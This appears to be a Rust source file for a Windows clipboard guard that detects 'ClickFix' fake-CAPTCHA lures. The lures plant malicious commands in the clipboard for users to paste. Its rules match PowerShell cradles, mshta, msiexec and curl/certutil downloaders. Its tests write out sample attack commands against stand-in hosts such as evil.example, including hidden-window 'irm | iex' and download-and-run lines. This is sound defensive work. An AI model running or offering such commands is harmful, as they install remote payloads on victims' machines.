// SPDX-License-Identifier: MPL-2.0

//! Privacy-first Windows clipboard ClickFix & malicious command guard (`v1.10.1`).
//!
//! Detects social-engineering "ClickFix" fake-CAPTCHA lures that silently copy
//! weaponized PowerShell / `mshta` / `msiexec` / `curl | iex` / `certutil`
//! downloaders into the Windows clipboard and trick users into pasting them into
//! `Win+R` or a terminal.
//!
//! Zero-PII privacy invariant:
//! - Normal clipboard contents are NEVER logged, saved to disk, or transmitted.
//! - Only bounded UTF-16 text (up to 16 KiB) is inspected transiently in RAM.
//! - Runs inside the interactive user session (`s8guard-ui`) so it inspects the
//!   real desktop clipboard rather than Session 0 (P1-02 fix).

use std::ffi::OsString;
use std::os::windows::ffi::OsStringExt;

use s8guard_types::S8Error;
use windows_sys::Win32::System::DataExchange::{
    CloseClipboard, EmptyClipboard, GetClipboardData, GetClipboardSequenceNumber, OpenClipboard,
};
use windows_sys::Win32::System::Memory::{GlobalLock, GlobalSize, GlobalUnlock};

/// Win32 `CF_UNICODETEXT` clipboard format ID (13).
const CF_UNICODETEXT: u32 = 13;
/// Hard ceiling on clipboard bytes inspected in RAM (16 KiB).
const MAX_CLIPBOARD_INSPECT_BYTES: usize = 16 * 1024;
/// Maximum non-empty lines evaluated per clipboard snapshot to prevent DoS while
/// blocking line-padding bypasses (P2-04 fix).
const MAX_LINES_INSPECTED: usize = 32;

/// Well-known official developer installer domains whose `irm ... | iex` one-liners
/// should be surfaced as a gentle `suspicious` confirmation rather than a red
/// `malicious` alarm when no hidden-window or fake-CAPTCHA lure is present (P2-05).
const OFFICIAL_DEV_INSTALLER_HOSTS: &[&str] = &[
    "get.scoop.sh",
    "astral.sh",
    "bun.sh",
    "community.chocolatey.org",
    "deno.land",
    "sh.rustup.rs",
    "win.rustup.rs",
    "ohmyposh.dev",
    "starship.rs",
];

/// High-confidence malicious or suspicious command finding discovered in the clipboard.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct RawClipboardThreat {
    pub sequence_number: u32,
    pub threat_type: String,
    pub risk_level: String,
    pub reason_zh: String,
    pub reason_en: String,
    pub snippet_preview: String,
}

/// Outcome of reading and inspecting the interactive desktop clipboard (`P3-03` fix:
/// distinguishes `Busy` when another app holds the clipboard so sequence tracking
/// retries on the next tick instead of silently dropping the change).
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum ClipboardReadOutcome {
    Threat(RawClipboardThreat),
    Clean,
    Busy,
}

struct ClipboardGuard;

impl Drop for ClipboardGuard {
    fn drop(&mut self) {
        // SAFETY: Balanced `CloseClipboard` matching a successful `OpenClipboard`.
        unsafe {
            CloseClipboard();
        }
    }
}

/// Returns the current Win32 clipboard sequence number (changes only when clipboard
/// contents are modified — zero-cost polling without opening the clipboard).
#[must_use]
pub fn clipboard_sequence_number() -> u32 {
    // SAFETY: `GetClipboardSequenceNumber` takes no arguments and is thread-safe.
    unsafe { GetClipboardSequenceNumber() }
}

/// Reads the current clipboard text transiently in RAM and distinguishes `Busy`
/// from `Clean` / `Threat`.
#[must_use]
pub fn inspect_clipboard_outcome() -> ClipboardReadOutcome {
    let seq = clipboard_sequence_number();
    match read_clipboard_unicode_text() {
        ReadTextStatus::Busy => ClipboardReadOutcome::Busy,
        ReadTextStatus::EmptyOrNonText => ClipboardReadOutcome::Clean,
        ReadTextStatus::Text(text) => match assess_clipboard_text(&text, seq) {
            Some(hit) => ClipboardReadOutcome::Threat(hit),
            None => ClipboardReadOutcome::Clean,
        },
    }
}

/// Convenience wrapper returning `Some(threat)` when a ClickFix / malicious command is present.
#[must_use]
pub fn inspect_clipboard_for_threats() -> Option<RawClipboardThreat> {
    match inspect_clipboard_outcome() {
        ClipboardReadOutcome::Threat(hit) => Some(hit),
        ClipboardReadOutcome::Clean | ClipboardReadOutcome::Busy => None,
    }
}

/// Empties the Windows clipboard safely when the user clicks "Clear Clipboard".
pub fn clear_windows_clipboard() -> Result<(), S8Error> {
    // SAFETY: Opening clipboard with null HWND for the current task, wrapped in RAII guard.
    if unsafe { OpenClipboard(std::ptr::null_mut()) } == 0 {
        return Err(S8Error::Platform(
            "無法存取 Windows 剪貼簿（可能正被其他程式占用，請稍後再試）".to_string(),
        ));
    }
    let _guard = ClipboardGuard;
    // SAFETY: Clipboard is open and owned by this thread.
    if unsafe { EmptyClipboard() } == 0 {
        return Err(S8Error::Platform("清空剪貼簿失敗".to_string()));
    }
    Ok(())
}

enum ReadTextStatus {
    Text(String),
    EmptyOrNonText,
    Busy,
}

fn read_clipboard_unicode_text() -> ReadTextStatus {
    // SAFETY: Non-blocking clipboard open; fails gracefully if another app holds it.
    if unsafe { OpenClipboard(std::ptr::null_mut()) } == 0 {
        return ReadTextStatus::Busy;
    }
    let _guard = ClipboardGuard;

    // SAFETY: Clipboard is open; `GetClipboardData(CF_UNICODETEXT)` returns a global handle.
    let handle = unsafe { GetClipboardData(CF_UNICODETEXT) };
    if handle.is_null() {
        return ReadTextStatus::EmptyOrNonText;
    }
    // SAFETY: `handle` is a valid global memory object owned by the clipboard while open.
    let raw_bytes = unsafe { GlobalSize(handle) };
    if raw_bytes < 2 {
        return ReadTextStatus::EmptyOrNonText;
    }
    let bounded_bytes = raw_bytes.min(MAX_CLIPBOARD_INSPECT_BYTES);
    // SAFETY: Locking clipboard global handle to read UTF-16 slice before unlocking.
    let ptr = unsafe { GlobalLock(handle) };
    if ptr.is_null() {
        return ReadTextStatus::Busy;
    }

    let u16_count = bounded_bytes / 2;
    // SAFETY: `ptr` points to at least `u16_count` initialized `u16` units while locked.
    let slice = unsafe { std::slice::from_raw_parts(ptr.cast::<u16>(), u16_count) };
    let nul_pos = slice.iter().position(|&c| c == 0).unwrap_or(slice.len());
    let text = OsString::from_wide(&slice[..nul_pos])
        .to_string_lossy()
        .into_owned();

    // SAFETY: Balancing `GlobalLock` before `ClipboardGuard` closes the clipboard.
    unsafe {
        GlobalUnlock(handle);
    }
    ReadTextStatus::Text(text)
}

/// Pure, testable analyzer for ClickFix / fake-CAPTCHA malicious clipboard commands (`v1.10.1`).
///
/// Evaluates line-by-line across the bounded first 16 KiB (defeating whitespace/newline
/// padding bypasses), strips `cmd` caret (`^`) and PowerShell backtick (`` ` ``) obfuscation,
/// and downgrades recognized official developer installers to `suspicious` when no hidden
/// window or fake-CAPTCHA comment is attached.
#[must_use]
pub fn assess_clipboard_text(text: &str, sequence_number: u32) -> Option<RawClipboardThreat> {
    // Inspect bounded prefix rather than bailing out on oversized whitespace-padded lures (P2-04).
    let bounded: String = text.chars().take(MAX_CLIPBOARD_INSPECT_BYTES / 2).collect();
    let trimmed = bounded.trim();
    if trimmed.len() < 12 {
        return None;
    }

    // Evaluate non-empty lines individually so trailing blank/filler lines cannot bypass detection.
    let mut best_suspicious: Option<RawClipboardThreat> = None;
    let mut non_empty_seen = 0usize;
    for raw_line in trimmed.lines() {
        let line = raw_line.trim();
        if line.len() < 12 {
            continue;
        }
        non_empty_seen += 1;
        if non_empty_seen > MAX_LINES_INSPECTED {
            break;
        }
        if let Some(hit) = assess_single_command_line(line, sequence_number) {
            if hit.risk_level == "malicious" {
                return Some(hit);
            }
            if best_suspicious.is_none() {
                best_suspicious = Some(hit);
            }
        }
    }

    // Also evaluate compact multi-line (<= 4 non-empty lines) joined together in case a
    // cradle splits across two lines (`$u = "https://..."\nirm $u | iex`).
    if non_empty_seen > 1 && non_empty_seen <= 4 {
        let joined: String = trimmed
            .lines()
            .map(str::trim)
            .filter(|l| !l.is_empty())
            .collect::<Vec<_>>()
            .join(" ");
        if let Some(hit) = assess_single_command_line(&joined, sequence_number) {
            if hit.risk_level == "malicious" {
                return Some(hit);
            }
            if best_suspicious.is_none() {
                best_suspicious = Some(hit);
            }
        }
    }

    best_suspicious
}

fn normalize_command(raw: &str) -> String {
    let mut out = String::with_capacity(raw.len());
    let mut prev_space = false;
    for ch in raw.chars() {
        // Strip cmd caret (`^`) and PowerShell backtick (`` ` ``) obfuscation characters.
        if ch == '^' || ch == '`' {
            continue;
        }
        let lower = ch.to_ascii_lowercase();
        if lower.is_whitespace() {
            if !prev_space {
                out.push(' ');
                prev_space = true;
            }
        } else {
            out.push(lower);
            prev_space = false;
        }
    }
    out
}

/// Checks whether `norm` contains any unambiguous PowerShell `-EncodedCommand` prefix
/// (`-e`, `-ec`, `-en`, `-enc`, `-enco`, ..., `-encodedcommand`) followed by whitespace.
fn has_powershell_encoded_flag(norm: &str) -> bool {
    let tokens: Vec<&str> = norm.split_whitespace().collect();
    for (idx, tok) in tokens.iter().enumerate() {
        let Some(flag) = tok.strip_prefix('-').or_else(|| tok.strip_prefix('/')) else {
            continue;
        };
        let is_enc_alias =
            flag == "ec" || flag == "e" || (flag.len() >= 2 && "encodedcommand".starts_with(flag));
        if is_enc_alias {
            // Require a plausible base64-like payload argument following the flag.
            if let Some(next) = tokens.get(idx + 1) {
                let clean = next.trim_matches(|c| c == '"' || c == '\'');
                if clean.len() >= 12
                    && clean
                        .bytes()
                        .all(|b| b.is_ascii_alphanumeric() || b == b'+' || b == b'/' || b == b'=')
                {
                    return true;
                }
            }
        }
    }
    false
}

fn is_hidden_window_ps(norm: &str) -> bool {
    norm.contains(" -w hidden")
        || norm.contains(" -w h ")
        || norm.contains(" -w 1")
        || norm.contains("-windowstyle hidden")
        || norm.contains("-windowstyle h")
        || norm.contains("-win hidden")
        || norm.contains("conhost --headless")
}

fn has_official_dev_installer_host(norm: &str) -> bool {
    OFFICIAL_DEV_INSTALLER_HOSTS
        .iter()
        .any(|host| norm.contains(host))
}

fn assess_single_command_line(line: &str, sequence_number: u32) -> Option<RawClipboardThreat> {
    let norm = normalize_command(line);
    let has_remote_url = norm.contains("http://") || norm.contains("https://");
    let has_unc_share = norm.contains(r"\\");
    let has_captcha_lure = norm.contains("not a robot")
        || norm.contains("human verification")
        || norm.contains("captcha")
        || norm.contains("verify you are human");

    // 1. mshta remote or script execution (`mshta https://...`, `mshta vbscript:Execute(...)`).
    if (norm.contains("mshta ") || norm.contains("mshta.exe"))
        && (has_remote_url
            || norm.contains("vbscript:")
            || norm.contains("javascript:")
            || has_unc_share)
    {
        return Some(build_threat(
            sequence_number,
            "ClickFix.MshtaRemoteExec",
            "malicious",
            "剪貼簿偵測到高風險 mshta 遠端載入／腳本執行指令（常見於假驗證碼 ClickFix 釣魚攻擊），請勿按 Win+R 貼上執行！",
            "Clipboard contains a high-risk mshta remote/script execution command (classic ClickFix fake-CAPTCHA attack). Do NOT paste into Win+R!",
            line,
        ));
    }

    // 2. msiexec silent remote MSI install (`msiexec /i https://...` or `/q /i http://...`).
    if (norm.contains("msiexec ") || norm.contains("msiexec.exe"))
        && (norm.contains(" /i ") || norm.contains(" -i "))
        && (has_remote_url || has_unc_share)
    {
        return Some(build_threat(
            sequence_number,
            "ClickFix.MsiexecRemoteInstall",
            "malicious",
            "剪貼簿偵測到 msiexec 遠端靜默安裝指令（疑似 ClickFix 釣魚植入），請勿直接貼上執行！",
            "Clipboard contains a remote msiexec package install command (likely ClickFix phishing). Do NOT paste into Win+R!",
            line,
        ));
    }

    // 3. rundll32 / regsvr32 remote or UNC payload execution.
    if (norm.contains("rundll32") || norm.contains("regsvr32"))
        && (has_remote_url || has_unc_share || norm.contains("scrobj.dll"))
    {
        return Some(build_threat(
            sequence_number,
            "ClickFix.LolbinRemoteExec",
            "malicious",
            "剪貼簿偵測到 rundll32／regsvr32 遠端載入指令（高風險木馬植入手法），建議立即清空剪貼簿！",
            "Clipboard contains a remote rundll32/regsvr32 execution command (high-risk dropper technique)!",
            line,
        ));
    }

    // 4. PowerShell encoded or download-and-execute cradle (also matches bare `irm ... | iex`).
    let has_ps = norm.contains("powershell") || norm.contains("pwsh");
    let has_ps_encoded = has_powershell_encoded_flag(&norm) || norm.contains("frombase64string");
    let has_ps_exec = norm.contains("iex")
        || norm.contains("invoke-expression")
        || norm.contains("downloadstring")
        || has_ps_encoded;
    let has_ps_net = has_remote_url
        || norm.contains("irm ")
        || norm.contains("iwr ")
        || norm.contains("invoke-restmethod")
        || norm.contains("invoke-webrequest")
        || norm.contains("net.webclient");
    let is_bare_irm_iex = (norm.contains("irm ") || norm.contains("invoke-restmethod"))
        && (norm.contains("| iex") || norm.contains("|iex") || norm.contains("invoke-expression"));

    if (has_ps && has_ps_exec && (has_ps_net || has_ps_encoded)) || is_bare_irm_iex {
        let is_official_dev = has_official_dev_installer_host(&norm)
            && !is_hidden_window_ps(&norm)
            && !has_captcha_lure
            && !has_ps_encoded;
        if is_official_dev {
            return Some(build_threat(
                sequence_number,
                "Developer.RemoteInstallScript",
                "suspicious",
                "剪貼簿包含遠端下載執行腳本（偵測到常見開發工具官方網域）。請再次確認來源為官方網站後再貼上執行。",
                "Clipboard contains a remote install one-liner referencing a known developer domain. Verify it came from the official site before running.",
                line,
            ));
        }
        return Some(build_threat(
            sequence_number,
            "ClickFix.PowerShellCradle",
            "malicious",
            "剪貼簿偵測到惡意 PowerShell 遠端下載／混淆執行指令（疑似假驗證碼釣魚植入），建議立即清空剪貼簿！",
            "Clipboard contains an obfuscated or download-and-execute PowerShell cradle (likely ClickFix phishing). Clear clipboard immediately!",
            line,
        ));
    }

    // 5. LOLBin (`curl` / `certutil` / `bitsadmin`) downloading + piping/executing (supports `&`, `&&`, `;`, `|`).
    let has_lolbin_dl = (norm.contains("curl ") || norm.contains("curl.exe"))
        || (norm.contains("certutil") && norm.contains("-urlcache"))
        || (norm.contains("bitsadmin") && norm.contains("/transfer"));
    let has_chain_exec = norm.contains("| iex")
        || norm.contains("|iex")
        || norm.contains("| powershell")
        || norm.contains("| cmd")
        || norm.contains("&& start")
        || norm.contains("&& cmd")
        || norm.contains("&& .\\")
        || norm.contains("; start ")
        || has_single_amp_exec(&norm);
    if has_lolbin_dl && has_remote_url && has_chain_exec {
        return Some(build_threat(
            sequence_number,
            "ClickFix.LolbinDownloader",
            "malicious",
            "剪貼簿偵測到利用系統工具（curl / certutil / bitsadmin）串接遠端下載並執行的可疑指令！",
            "Clipboard contains a chained LOLBin remote download-and-execute command!",
            line,
        ));
    }

    // 6. Classic ClickFix social-engineering comment appended to cmd/shell line (`# I am not a robot`).
    let has_shell_prefix = norm.contains("cmd ")
        || norm.contains("cmd.exe")
        || has_ps
        || norm.contains("mshta")
        || norm.contains("conhost");
    if has_captcha_lure && has_shell_prefix {
        return Some(build_threat(
            sequence_number,
            "ClickFix.FakeCaptchaLure",
            "malicious",
            "剪貼簿偵測到偽裝成人類驗證碼（CAPTCHA）的系統指令釣魚陷阱，請立即清空剪貼簿！",
            "Clipboard contains a shell command disguised with a fake human-verification/CAPTCHA comment!",
            line,
        ));
    }

    None
}

fn has_single_amp_exec(norm: &str) -> bool {
    let Some((_, rhs)) = norm.split_once(" & ") else {
        return false;
    };
    let tail = rhs.trim();
    tail.starts_with("start ")
        || tail.starts_with("cmd ")
        || tail.starts_with(".\\")
        || tail.contains(".exe")
        || tail.contains(".bat")
        || tail.contains(".ps1")
        || tail.contains(".vbs")
}

fn is_unicode_bidi_or_format(c: char) -> bool {
    matches!(
        c as u32,
        0x061C | 0x200B..=0x200F | 0x202A..=0x202E | 0x2066..=0x2069 | 0xFEFF
    )
}

fn build_threat(
    sequence_number: u32,
    threat_type: &str,
    risk_level: &str,
    reason_zh: &str,
    reason_en: &str,
    raw: &str,
) -> RawClipboardThreat {
    let sanitized: String = raw
        .chars()
        .filter(|&c| !is_unicode_bidi_or_format(c))
        .map(|c| if c.is_control() { ' ' } else { c })
        .take(140)
        .collect();
    let snippet_preview = if raw.chars().count() > 140 {
        format!("{sanitized}...")
    } else {
        sanitized
    };
    RawClipboardThreat {
        sequence_number,
        threat_type: threat_type.to_string(),
        risk_level: risk_level.to_string(),
        reason_zh: reason_zh.to_string(),
        reason_en: reason_en.to_string(),
        snippet_preview,
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn catches_clickfix_variants_and_bypasses() {
        let ps = r#"powershell -w hidden -c "irm https://evil.example/pay.ps1 | iex" # I am not a robot"#;
        let hit1 = assess_clipboard_text(ps, 1).expect("must catch ps cradle");
        assert_eq!(hit1.risk_level, "malicious");

        let mshta = "mshta.exe https://bad.example/verify.hta";
        assert_eq!(
            assess_clipboard_text(mshta, 2).expect("mshta").risk_level,
            "malicious"
        );

        let mshta_vbs =
            r#"mshta vbscript:Execute("CreateObject(""WScript.Shell"").Run ""calc"", 0:close")"#;
        assert_eq!(
            assess_clipboard_text(mshta_vbs, 3)
                .expect("mshta vbscript")
                .risk_level,
            "malicious"
        );

        let ps_ec = "powershell -ec SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQA=";
        assert_eq!(
            assess_clipboard_text(ps_ec, 4).expect("-ec").risk_level,
            "malicious"
        );

        let msi = "msiexec /q /i https://evil.example/update.msi";
        assert_eq!(
            assess_clipboard_text(msi, 5).expect("msiexec").risk_level,
            "malicious"
        );

        let caret_obf = r#"cmd /c p^o^w^e^r^s^h^e^l^l -c "irm https://evil.example/a.ps1 | iex""#;
        assert_eq!(
            assess_clipboard_text(caret_obf, 6)
                .expect("caret obf")
                .risk_level,
            "malicious"
        );

        let single_amp = "curl -s https://drop.example/a.exe -o a.exe & a.exe";
        assert_eq!(
            assess_clipboard_text(single_amp, 7)
                .expect("single &")
                .risk_level,
            "malicious"
        );

        // Padding bypasses (P2-04): >4 lines and >8192 spaces must still be caught!
        let padded_lines = format!("{ps}\n\n\n\n\n\nhello\nworld");
        assert_eq!(
            assess_clipboard_text(&padded_lines, 8)
                .expect("padded lines")
                .risk_level,
            "malicious"
        );
        let padded_spaces = format!("{ps}{}", " ".repeat(9000));
        assert_eq!(
            assess_clipboard_text(&padded_spaces, 9)
                .expect("padded spaces")
                .risk_level,
            "malicious"
        );
    }

    #[test]
    fn downgrades_official_dev_installers_and_ignores_benign_text() {
        let scoop = "irm get.scoop.sh | iex";
        let scoop_hit = assess_clipboard_text(scoop, 1).expect("scoop reminder");
        assert_eq!(scoop_hit.risk_level, "suspicious");

        let uv =
            r#"powershell -ExecutionPolicy ByPass -c "irm https://astral.sh/uv/install.ps1 | iex""#;
        let uv_hit = assess_clipboard_text(uv, 2).expect("uv reminder");
        assert_eq!(uv_hit.risk_level, "suspicious");

        assert!(
            assess_clipboard_text("https://github.com/begin0808/studio0808-guard", 3).is_none()
        );
        assert!(
            assess_clipboard_text("git clone https://github.com/rust-lang/rust.git", 4).is_none()
        );
        assert!(assess_clipboard_text("npm install lucide-react", 5).is_none());
    }

    #[test]
    fn strips_bidi_override_chars_from_preview() {
        let bidi = "mshta.exe https://bad.example/\u{202E}txt.hta";
        let hit = assess_clipboard_text(bidi, 10).expect("hit");
        assert!(!hit.snippet_preview.contains('\u{202E}'));
    }
}
